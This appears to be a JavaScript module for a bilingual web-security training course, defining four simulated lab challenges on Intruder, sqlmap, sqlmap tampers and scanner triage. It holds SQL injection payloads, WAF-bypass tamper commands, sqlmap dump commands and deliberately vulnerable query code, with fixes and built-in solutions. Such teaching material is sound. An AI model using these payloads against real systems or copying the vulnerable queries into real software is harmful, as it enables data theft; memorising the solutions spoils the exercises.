/* Sesión 6 · Automatización: Intruder, sqlmap (simulado), tampers y triaje de un escáner. */
import { esc, L } from '../util.js';
import { waf403 } from '../kit.js';

const intruder = {
  id: 's06-intruder', t: L('Intruder: qué deja pasar el filtro', 'Intruder: what the filter lets through'), kind: 'tool', ctx: 'mysql', tool: 'intruder', wstg: 'INPV-05', lvl: 2,
  brief: L('El acceso responde 403 a casi todo lo que conoces. En lugar de adivinar, lanza una lista de cargas contra el campo «clave» y busca la respuesta distinta.', 'The login answers 403 to almost everything you know. Instead of guessing, fire a payload list at the "clave" field and look for the odd response.'),
  goal: { u: L('Usa la lista «Acceso» del Intruder sobre el campo clave y entra como admin.', 'Use the Intruder "Login" list on the clave field and log in as admin.'), r: L('El filtro ahora bloquea también las barras verticales. Queda al menos una carga de la lista que funciona.', 'The filter now blocks pipes as well. At least one payload in the list still works.') },
  hints: [L('Envía primero un acceso normal al Intruder y marca solo el valor de clave con §.', 'Send a normal login to the Intruder first and mark only the clave value with §.'), L('Ordena por longitud: el 403 mide siempre lo mismo, el fallo de acceso también. La que no se parece a ninguna es la buena.', 'Sort by length: the 403 always has the same size, and so does the failed login. The one that matches neither is the winner.'), L('En MySQL, || es OR. Y al restar dos textos sale un número: \'\'-\'\' vale 0. Si comparas una contraseña con 0, MySQL la convierte a número… y casi todas valen 0.', 'In MySQL, || is OR. And subtracting two strings gives a number: \'\'-\'\' is 0. Compare a password with 0 and MySQL converts it to a number… and nearly all of them are 0.')],
  why: L('Una lista negra describe los ataques que conocía quien la escribió. El lenguaje tiene muchas más formas de decir «siempre cierto».', 'A blocklist describes the attacks its author knew. The language has many more ways of saying "always true".'),
  fix: L('Consulta preparada y hash de contraseña. Además, limita los intentos de acceso: un Intruder necesita volumen.', 'A prepared statement and a password hash. Also limit login attempts: an Intruder needs volume.'),
  code: { u: `if (preg_match('/\\bor\\b|--|#|\\s|=|\\/\\*/i', $u.$p)) http_response_code(403);
$q = "SELECT login FROM usuarios WHERE login='$u' AND clave='$p'";`, r: `if (preg_match('/\\bor\\b|--|#|\\s|=|\\/\\*|\\|/i', $u.$p)) http_response_code(403);
$q = "SELECT login FROM usuarios WHERE login='$u' AND clave='$p'";`, s: '' },
  ref: { u: "usuario=admin · clave='||'1\n→ login='admin' AND clave='' OR '1'", r: "usuario=admin · clave='-'\n→ login='admin' AND clave=''-''   (clave=0, y 'T9!…' vale 0)" },
  site: {
    host: 'gestion.lab', dbms: 'mysql', title: 'Gestión Interna', nav: [['/entrar', 'Entrar']], hideErrors: true,
    db: () => ({ tables: [{ name: 'usuarios', cols: 'id INTEGER PRIMARY KEY, login TEXT, clave TEXT', rows: [[1, 'admin', 'T9!roble-lejano'], [2, 'carla', 'carla-1990']] }] }),
    pages: {
      '/': c => c.redirect('/entrar'),
      '/entrar': c => {
        const form = '<form method="POST" action="/entrar"><label>Usuario <input name="usuario"></label><label>Contraseña <input name="clave" type="password"></label><button>Entrar</button></form>';
        if (c.req.method !== 'POST') return c.page('Entrar', '<h1>Entrar</h1>' + form);
        const u = c.post('usuario') ?? '', p = c.post('clave') ?? '', re = c.level === 'u' ? /\bor\b|--|#|\s|=|\/\*/i : /\bor\b|--|#|\s|=|\/\*|\|/i;
        if (re.test(u + p)) return waf403(c, 'WAF-960');
        const r = c.q(`SELECT login FROM usuarios WHERE login='${u}' AND clave='${p}'`);
        return c.page('Entrar', r.ok && r.rows.length ? `<h1>Hola, ${esc(r.rows[0][0])}</h1>${r.rows[0][0] === 'admin' ? `<p>Clave de custodia: <code>${c.site.F}</code></p>` : ''}` : '<h1>Credenciales no válidas</h1>' + form);
      },
    },
  },
  start: { u: 'GET /entrar HTTP/1.1', r: 'GET /entrar HTTP/1.1' },
  startBody: { method: 'POST', url: '/entrar', body: 'usuario=admin&clave=§x§' },
  solve: { u: h => h.post('/entrar', { usuario: 'admin', clave: "'||'1" }), r: h => h.post('/entrar', { usuario: 'admin', clave: "'-'" }) },
};

const sqlmap = {
  id: 's06-sqlmap', t: L('sqlmap: del parámetro al volcado', 'sqlmap: from parameter to dump'), kind: 'tool', ctx: 'mysql', tool: 'curl', wstg: 'INPV-05', lvl: 2,
  brief: L('Ya sabes hacerlo a mano; ahora aprende a dirigir la herramienta. La Terminal incluye una versión simulada de sqlmap que lanza peticiones reales contra este sitio ficticio. Míralas en el Historial.', 'You can do it by hand; now learn to drive the tool. The Terminal includes a simulated sqlmap that sends actual requests to this fictitious site. Watch them in the History.'),
  goal: { u: L('Enumera la base de datos a partir de /articulo?id=1 y vuelca la tabla que contiene la bandera.', 'Enumerate the database starting at /articulo?id=1 and dump the table holding the flag.'), r: L('El parámetro id ya está corregido. El fallo está en la cookie «moneda», que sqlmap no prueba con el nivel por defecto.', 'The id parameter is fixed. The flaw is in the "moneda" cookie, which sqlmap does not test at the default level.') },
  hints: [L('Empieza por sqlmap -u "http://revista.lab/articulo?id=1" --batch y lee qué técnica encuentra.', 'Start with sqlmap -u "http://revista.lab/articulo?id=1" --batch and read which technique it finds.'), L('Después --dbs, --tables, --columns -T tabla y --dump -T tabla. Vuelca solo la tabla que necesitas.', 'Then --dbs, --tables, --columns -T table and --dump -T table. Dump only the table you need.'), L('Las cookies se prueban a partir de --level 2: --cookie "moneda=EUR" --level 2 -p moneda.', 'Cookies are tested from --level 2: --cookie "moneda=EUR" --level 2 -p moneda.')],
  why: L('sqlmap no hace magia: prueba límites (comilla, paréntesis), confirma con condiciones verdaderas y falsas, cuenta columnas y extrae. Si no le das la petición correcta, dirá que no hay nada.', 'sqlmap does no magic: it tries boundaries (quote, parenthesis), confirms with true and false conditions, counts columns and extracts. If you do not give it the right request, it will say there is nothing.'),
  fix: L('Parametrizar todas las entradas, no solo las que aparecen en la URL. Un escaneo automático deja cientos de peticiones: alerta por volumen y por patrones.', 'Parameterise every input, not only those in the URL. An automated scan leaves hundreds of requests: alert on volume and patterns.'),
  code: { u: `$q = "SELECT titulo, cuerpo FROM articulos WHERE id = $id";`, r: `$st = $db->prepare("SELECT titulo, cuerpo FROM articulos WHERE id = ?");
// …pero más abajo:
$q = "SELECT simbolo FROM monedas WHERE cod = '" . $_COOKIE['moneda'] . "'";`, s: '' },
  ref: { u: 'sqlmap -u "http://revista.lab/articulo?id=1" --batch --tables\nsqlmap -u "http://revista.lab/articulo?id=1" --batch --dump -T suscripciones_vip', r: 'sqlmap -u "http://revista.lab/articulo?id=1" --cookie "moneda=EUR" --level 2 -p moneda --batch --dump -T suscripciones_vip' },
  site: {
    host: 'revista.lab', dbms: 'mysql', dbName: 'revista', title: 'Revista Cumbre', nav: [['/articulo?id=1', 'Artículo 1'], ['/articulo?id=2', 'Artículo 2']], hideErrors: true,
    db: F => ({ tables: [{ name: 'articulos', cols: 'id INTEGER PRIMARY KEY, titulo TEXT, cuerpo TEXT', rows: [[1, 'Rutas de invierno', 'Cinco itinerarios con nieve.'], [2, 'Refugios abiertos', 'Dónde dormir en diciembre.']] }, { name: 'monedas', cols: 'cod TEXT, simbolo TEXT', rows: [['EUR', '€'], ['USD', '$']] }, { name: 'suscripciones_vip', cols: 'id INTEGER PRIMARY KEY, titular TEXT, codigo TEXT', rows: [[1, 'demo', 'SIN-VALOR'], [2, 'direccion', F]] }] }),
    pages: {
      '/': c => c.redirect('/articulo?id=1'),
      '/articulo': c => {
        const id = c.get('id') ?? '1', m = c.cookie('moneda'); if (m === undefined) c.setCookie('moneda', 'EUR');
        const r = c.level === 'u' ? c.q(`SELECT titulo, cuerpo FROM articulos WHERE id = ${id}`) : c.safe('SELECT titulo, cuerpo FROM articulos WHERE id = ?', [parseInt(id, 10) || 0]);
        const s = c.level === 'r' ? c.q(`SELECT simbolo FROM monedas WHERE cod = '${m ?? 'EUR'}'`) : c.safe('SELECT simbolo FROM monedas WHERE cod = ?', [m ?? 'EUR']);
        const art = r.ok && r.rows.length ? `<h1>${esc(r.rows[0][0])}</h1><p>${esc(r.rows[0][1])}</p>` : '<h1>Artículo no encontrado</h1>';
        return c.page('Artículo', `${art}<p>Suscripción anual: 24 <span>${esc(s.ok && s.rows.length ? s.rows[0][0] : '')}</span></p>`);
      },
    },
  },
  start: { u: 'GET /articulo?id=1 HTTP/1.1', r: 'GET /articulo?id=1 HTTP/1.1' },
  solve: { u: h => h.sqlmap('sqlmap -u "http://revista.lab/articulo?id=1" --batch --dump -T suscripciones_vip'), r: h => { h.no(h.sqlmap('sqlmap -u "http://revista.lab/articulo?id=1" --cookie "moneda=EUR" --batch --dump -T suscripciones_vip')); return h.sqlmap('sqlmap -u "http://revista.lab/articulo?id=1" --cookie "moneda=EUR" --level 2 -p moneda --batch --dump -T suscripciones_vip'); } },
};

const tamper = {
  id: 's06-tamper', t: L('Tampers: adaptar la herramienta al filtro', 'Tampers: fitting the tool to the filter'), kind: 'tool', ctx: 'mysql', tool: 'curl', wstg: 'INPV-05', lvl: 3,
  brief: L('sqlmap dice que el parámetro no parece inyectable, pero tú sabes que lo es. Hay un filtro en medio. Averigua a mano qué bloquea y elige el tamper adecuado.', 'sqlmap says the parameter does not seem injectable, but you know it is. There is a filter in between. Work out by hand what it blocks and choose the right tamper.'),
  goal: { u: L('El filtro rechaza los espacios. Consigue el volcado de la tabla «reservado».', 'The filter rejects spaces. Get the dump of table "reservado".'), r: L('Además de los espacios, rechaza las palabras clave escritas todo en mayúsculas o todo en minúsculas.', 'Besides spaces, it rejects keywords written all upper case or all lower case.') },
  hints: [L('Prueba en el Repeater: id=1, id=1 AND 1=1, id=1/**/AND/**/1=1. Fíjate en cuál devuelve 403.', 'Try in the Repeater: id=1, id=1 AND 1=1, id=1/**/AND/**/1=1. Note which returns 403.'), L('--tamper=space2comment cambia cada espacio por /**/. En la terminal, «sqlmap --list-tampers» muestra los disponibles.', '--tamper=space2comment turns each space into /**/. In the terminal, "sqlmap --list-tampers" shows the available ones.'), L('Los tampers se encadenan con comas: space2comment,randomcase.', 'Tampers are chained with commas: space2comment,randomcase.')],
  why: L('Un «no inyectable» de la herramienta solo significa que sus cargas no funcionaron. El filtro cambió el resultado del escaneo, no la vulnerabilidad.', 'A "not injectable" verdict from the tool only means its payloads failed. The filter changed the scan result, not the vulnerability.'),
  fix: L('Corregir la consulta. Un WAF es una capa extra que gana tiempo, no la corrección; y conviene probarlo con variantes, no solo con el caso típico.', 'Fix the query. A WAF is an extra layer that buys time, not the fix; and it should be tested with variants, not just the textbook case.'),
  code: { u: `if (str_contains($id, ' ')) http_response_code(403);
$q = "SELECT nombre, notas FROM fichas WHERE id = $id";`, r: `if (str_contains($id, ' ') ||
    preg_match('/\\b(SELECT|UNION|AND|OR|FROM|select|union|and|or|from)\\b/', $id))
  http_response_code(403);`, s: '' },
  ref: { u: 'sqlmap -u "http://fichas.lab/ficha?id=1" --tamper=space2comment --batch --dump -T reservado', r: 'sqlmap -u "http://fichas.lab/ficha?id=1" --tamper=space2comment,randomcase --batch --dump -T reservado' },
  site: {
    host: 'fichas.lab', dbms: 'mysql', dbName: 'fichas', title: 'Archivo de Fichas', nav: [['/ficha?id=1', 'Ficha 1'], ['/ficha?id=2', 'Ficha 2']], hideErrors: true,
    db: F => ({ tables: [{ name: 'fichas', cols: 'id INTEGER PRIMARY KEY, nombre TEXT, notas TEXT', rows: [[1, 'Expediente A', 'Cerrado en 2024.'], [2, 'Expediente B', 'En revisión.']] }, { name: 'reservado', cols: 'id INTEGER PRIMARY KEY, dato TEXT', rows: [[1, F]] }] }),
    pages: {
      '/': c => c.redirect('/ficha?id=1'),
      '/ficha': c => {
        const id = c.get('id') ?? '1';
        if (id.includes(' ') || (c.level === 'r' && /\b(SELECT|UNION|AND|OR|FROM|select|union|and|or|from)\b/.test(id))) return waf403(c, 'WAF-970');
        const r = c.q(`SELECT nombre, notas FROM fichas WHERE id = ${id}`);
        return c.page('Ficha', r.ok && r.rows.length ? `<h1>${esc(r.rows[0][0])}</h1><p>${esc(r.rows[0][1])}</p>` : '<h1>Ficha no encontrada</h1>');
      },
    },
  },
  start: { u: 'GET /ficha?id=1 HTTP/1.1', r: 'GET /ficha?id=1 HTTP/1.1' },
  solve: { u: h => { h.no(h.sqlmap('sqlmap -u "http://fichas.lab/ficha?id=1" --batch --dump -T reservado')); return h.sqlmap('sqlmap -u "http://fichas.lab/ficha?id=1" --tamper=space2comment --batch --dump -T reservado'); }, r: h => { h.no(h.sqlmap('sqlmap -u "http://fichas.lab/ficha?id=1" --tamper=space2comment --batch --dump -T reservado')); return h.sqlmap('sqlmap -u "http://fichas.lab/ficha?id=1" --tamper=space2comment,randomcase --batch --dump -T reservado'); } },
};

const VER = [['tp', L('Confirmada', 'Confirmed')], ['fp-int', L('Falso positivo: conversión a entero', 'False positive: integer cast')], ['fp-eco', L('Falso positivo: eco de tu entrada', 'False positive: echo of your input')], ['fp-lento', L('Falso positivo: página siempre lenta', 'False positive: page is always slow')], ['fp-val', L('Falso positivo: error de validación', 'False positive: validation error')]];
const TRI = ['tp', 'fp-int', 'fp-lento', 'fp-val', 'tp', 'fp-eco'];
const triaje = {
  id: 's06-triaje', t: L('Triaje: el escáner ha dado seis alertas', 'Triage: the scanner raised six alerts'), kind: 'detect', ctx: 'mysql', tool: 'burp', wstg: 'INPV-05', lvl: 2,
  brief: L('El escaneo automático de aseguradora.lab marca seis entradas como «posible inyección SQL». El cliente quiere un informe sin ruido. Verifica cada alerta a mano.', 'The automated scan of aseguradora.lab flags six inputs as "possible SQL injection". The client wants a report without noise. Verify each alert by hand.'),
  goal: { u: L('Separa las alertas reales de los falsos positivos.', 'Separate the real alerts from the false positives.'), r: L('Acierta también el motivo exacto de cada falso positivo.', 'Also give the exact reason for each false positive.') },
  hints: [L('Para cada alerta, busca una segunda prueba independiente. Si no la hay, no la reportes como confirmada.', 'For each alert, look for a second independent test. Without one, do not report it as confirmed.'), L('Compara SLEEP(0) con SLEEP(5): si tarda igual, el retardo no es tuyo. Compara «1 AND 1=2» con «1»: si no cambia nada, algo está convirtiendo a entero.', 'Compare SLEEP(0) with SLEEP(5): if it takes the same, the delay is not yours. Compare "1 AND 1=2" with "1": if nothing changes, something is casting to integer.'), L('Hay dos reales: una muestra el error del motor y la otra cambia de contenido con una condición falsa.', 'Two are real: one shows the engine error and the other changes content with a false condition.')],
  why: L('Un escáner prioriza no dejarse nada, así que exagera. Cada falso positivo que entregas resta credibilidad a los hallazgos reales.', 'A scanner prefers to miss nothing, so it overreports. Every false positive you deliver undermines the real findings.'),
  fix: L('Corrige las dos consultas confirmadas y documenta por qué se descartaron las otras cuatro: ahorra la misma discusión en la próxima revisión.', 'Fix the two confirmed queries and document why the other four were dismissed: it saves the same discussion at the next review.'),
  code: { u: '# Alertas del escáner\n1. GET  /poliza?id=     respuesta distinta con AND 1=2\n2. GET  /oficina?id=    acepta «1 AND 1=1» sin error\n3. GET  /simulador?x=   tardó 5,0 s con SLEEP(5)\n4. GET  /siniestro?n=   error 500 al enviar una comilla\n5. GET  /agente?nif=    error SQL en la respuesta\n6. GET  /ayuda?tema=    la longitud cambia con la carga', r: '# Las mismas alertas: ahora con motivo', s: '' },
  ref: { u: 'Reales: /poliza (booleana) y /agente (error).', r: 'poliza=confirmada · oficina=conversión a entero · simulador=siempre lenta · siniestro=validación · agente=confirmada · ayuda=eco' },
  site: {
    host: 'aseguradora.lab', dbms: 'mysql', title: 'Seguros Dorna', nav: [['/poliza?id=1', 'Póliza'], ['/oficina?id=1', 'Oficina'], ['/simulador?x=1', 'Simulador'], ['/siniestro?n=1', 'Siniestro'], ['/agente?nif=A1', 'Agente'], ['/ayuda?tema=pagos', 'Ayuda']],
    db: () => ({ tables: [{ name: 'polizas', cols: 'id INTEGER PRIMARY KEY, ramo TEXT', rows: [[1, 'Hogar'], [2, 'Auto']] }, { name: 'oficinas', cols: 'id INTEGER PRIMARY KEY, ciudad TEXT', rows: [[1, 'Soria'], [2, 'Lugo']] }, { name: 'agentes', cols: 'id INTEGER PRIMARY KEY, nif TEXT, nombre TEXT', rows: [[1, 'A1', 'Marta Gil']] }] }),
    pages: {
      '/': c => c.page('Inicio', '<h1>Seguros Dorna</h1>'),
      '/poliza': c => { const r = c.q(`SELECT ramo FROM polizas WHERE id = ${c.get('id') ?? 1}`); return c.page('Póliza', r.ok && r.rows.length ? `<h1>Póliza de ${esc(r.rows[0][0])}</h1><p>Vigente.</p>` : '<h1>Sin resultados</h1>'); },
      '/oficina': c => { const r = c.q(`SELECT ciudad FROM oficinas WHERE id = ${parseInt(c.get('id') ?? '1', 10) || 0}`); return c.page('Oficina', r.rows.length ? `<h1>Oficina de ${esc(r.rows[0][0])}</h1>` : '<h1>Sin oficina</h1>'); },
      '/simulador': c => { c.site.backend.delay += 5000; return c.page('Simulador', '<h1>Cálculo terminado</h1><p>Prima estimada: 214 €</p>'); },
      '/siniestro': c => (/^\d+$/.test(c.get('n') ?? '1') ? c.page('Siniestro', '<h1>Siniestro registrado</h1>') : { status: 500, body: c.page('Error', '<h1>500</h1><p>NumberFormatException: el número de siniestro no es válido.</p>') }),
      '/agente': c => { const r = c.q(`SELECT nombre FROM agentes WHERE nif = '${c.get('nif') ?? 'A1'}'`); if (!r.ok) return c.page('Agente', c.dbError(r)); return c.page('Agente', r.rows.length ? `<h1>${esc(r.rows[0][0])}</h1>` : '<h1>Sin agente</h1>'); },
      '/ayuda': c => c.page('Ayuda', `<h1>Ayuda</h1><p>No hay artículos sobre «${esc(c.get('tema') ?? '')}».</p>`),
    },
  },
  start: { u: 'GET /poliza?id=1 HTTP/1.1', r: 'GET /poliza?id=1 HTTP/1.1' },
  report: {
    type: 'rows', label: L('Veredicto por alerta', 'Verdict per alert'), options: VER,
    rows: { u: [['/poliza?id=', L('contenido distinto', 'different content')], ['/oficina?id=', L('acepta AND 1=1', 'accepts AND 1=1')], ['/simulador?x=', L('tarda 5 s', 'takes 5 s')], ['/siniestro?n=', L('500 con comilla', '500 on a quote')], ['/agente?nif=', L('error SQL', 'SQL error')], ['/ayuda?tema=', L('longitud distinta', 'different length')]] },
    check(a, lvl) { const ok = TRI.filter((t, i) => (lvl === 'u' ? !!a[i] && (a[i] === 'tp') === (t === 'tp') : a[i] === t)).length; return ok === 6 ? { ok: true, msg: L('Informe limpio: dos hallazgos reales y cuatro descartes justificados.', 'Clean report: two real findings and four justified dismissals.') } : { ok: false, msg: L(`${ok}/6 veredictos correctos.`, `${ok}/6 verdicts right.`) }; },
  },
  solve: { u: h => h.report(TRI), r: h => h.report(TRI) },
};

export const SESSION_06 = {
  id: 's06', icon: 'terminal', mins: 75,
  title: L('Automatización con criterio', 'Automation with judgement'), goal: L('Dirige Intruder, sqlmap y un escáner sin creerte todo lo que dicen.', 'Drive an Intruder, sqlmap and a scanner without believing everything they say.'),
  theory: [
    L('El Intruder sustituye las marcas § por cada valor de una lista. No interpreta nada: eres tú quien busca la respuesta que se sale de lo normal por estado, longitud, tiempo o texto.', 'The Intruder replaces the § marks with each value of a list. It interprets nothing: you look for the response that stands out by status, length, time or text.'),
    L('sqlmap encadena detección, identificación del motor y extracción. Dale la petición exacta (-u, --data, --cookie, -p), sube --level solo si hace falta y vuelca lo mínimo (-T, -C).', 'sqlmap chains detection, fingerprinting and extraction. Give it the exact request (-u, --data, --cookie, -p), raise --level only when needed and dump the minimum (-T, -C).'),
    L('Una herramienta se equivoca en los dos sentidos: calla cuando un filtro la frena y grita cuando algo se parece a una inyección. Tu trabajo es la verificación.', 'A tool is wrong in both directions: silent when a filter stops it, loud when something merely looks like injection. Your job is verification.'),
  ],
  wstg: ['INPV-05'], res: ['sqlmap-wiki', 'wstg-sqli', 'ps-sqli'],
  steps: [L('Acordar con el cliente ritmo y ventana de escaneo', 'Agree on rate and scanning window with the client'), L('Confirmar a mano antes de automatizar', 'Confirm by hand before automating'), L('Dar a la herramienta la petición completa', 'Give the tool the full request'), L('Volcar solo la evidencia necesaria', 'Dump only the evidence needed'), L('Verificar cada alerta con una segunda prueba', 'Verify each alert with a second test'), L('Guardar órdenes y salidas para el informe', 'Keep commands and output for the report')],
  ch: [intruder, sqlmap, tamper, triaje],
};
